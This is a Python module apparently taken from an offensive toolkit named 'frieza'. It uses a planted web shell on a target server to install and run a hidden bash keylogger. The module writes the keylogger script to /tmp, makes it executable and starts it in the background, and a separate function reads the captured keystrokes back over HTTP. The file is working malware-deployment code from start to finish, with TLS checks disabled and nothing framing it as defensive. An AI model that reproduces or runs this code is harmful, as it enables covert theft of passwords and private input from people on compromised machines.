# ============================================================================
# FILE: frieza/modules/keylogger.py - FULLY FLESHED OUT
# ============================================================================
import requests
import urllib3
from urllib.parse import quote

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

class Keylogger:
    """Keylogger installation module."""
    
    def __init__(self, url, print_func=None):
        self.url = url
        self.print_func = print_func or (lambda x, c='white': print(x))
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
        self.shell_url = f"{url}/shell.php"
    
    def install_keylogger(self):
        """
        Install a keylogger on the target system.
        
        Returns:
            str: Result message
        """
        if self.print_func:
            self.print_func("  ⌨️  Installing keylogger...", 'yellow')
        
        # Simple bash keylogger script
        keylogger_script = """#!/bin/bash
while true; do
    sudo cat /dev/input/event0 >> /tmp/.keylog.txt 2>/dev/null
    sleep 1
done"""
        
        try:
            # Create keylogger script
            command = f"echo '{keylogger_script}' > /tmp/keylogger.sh"
            self.session.get(f"{self.shell_url}?cmd={quote(command)}", timeout=10, verify=False)
            
            # Make executable
            command = "chmod +x /tmp/keylogger.sh"
            self.session.get(f"{self.shell_url}?cmd={quote(command)}", timeout=10, verify=False)
            
            # Run in background
            command = "nohup /tmp/keylogger.sh &"
            response = self.session.get(f"{self.shell_url}?cmd={quote(command)}", timeout=10, verify=False)
            
            if self.print_func:
                self.print_func("    ✓ Keylogger installed", 'green')
            
            return "Keylogger installed successfully - Logs saved to /tmp/.keylog.txt"
        except Exception as e:
            return f"Error: {str(e)}"
    
    def retrieve_logs(self):
        """Retrieve keylogger logs."""
        try:
            command = "cat /tmp/.keylog.txt"
            response = self.session.get(f"{self.shell_url}?cmd={quote(command)}", timeout=10, verify=False)
            return response.text
        except Exception as e:
            return f"Error: {str(e)}"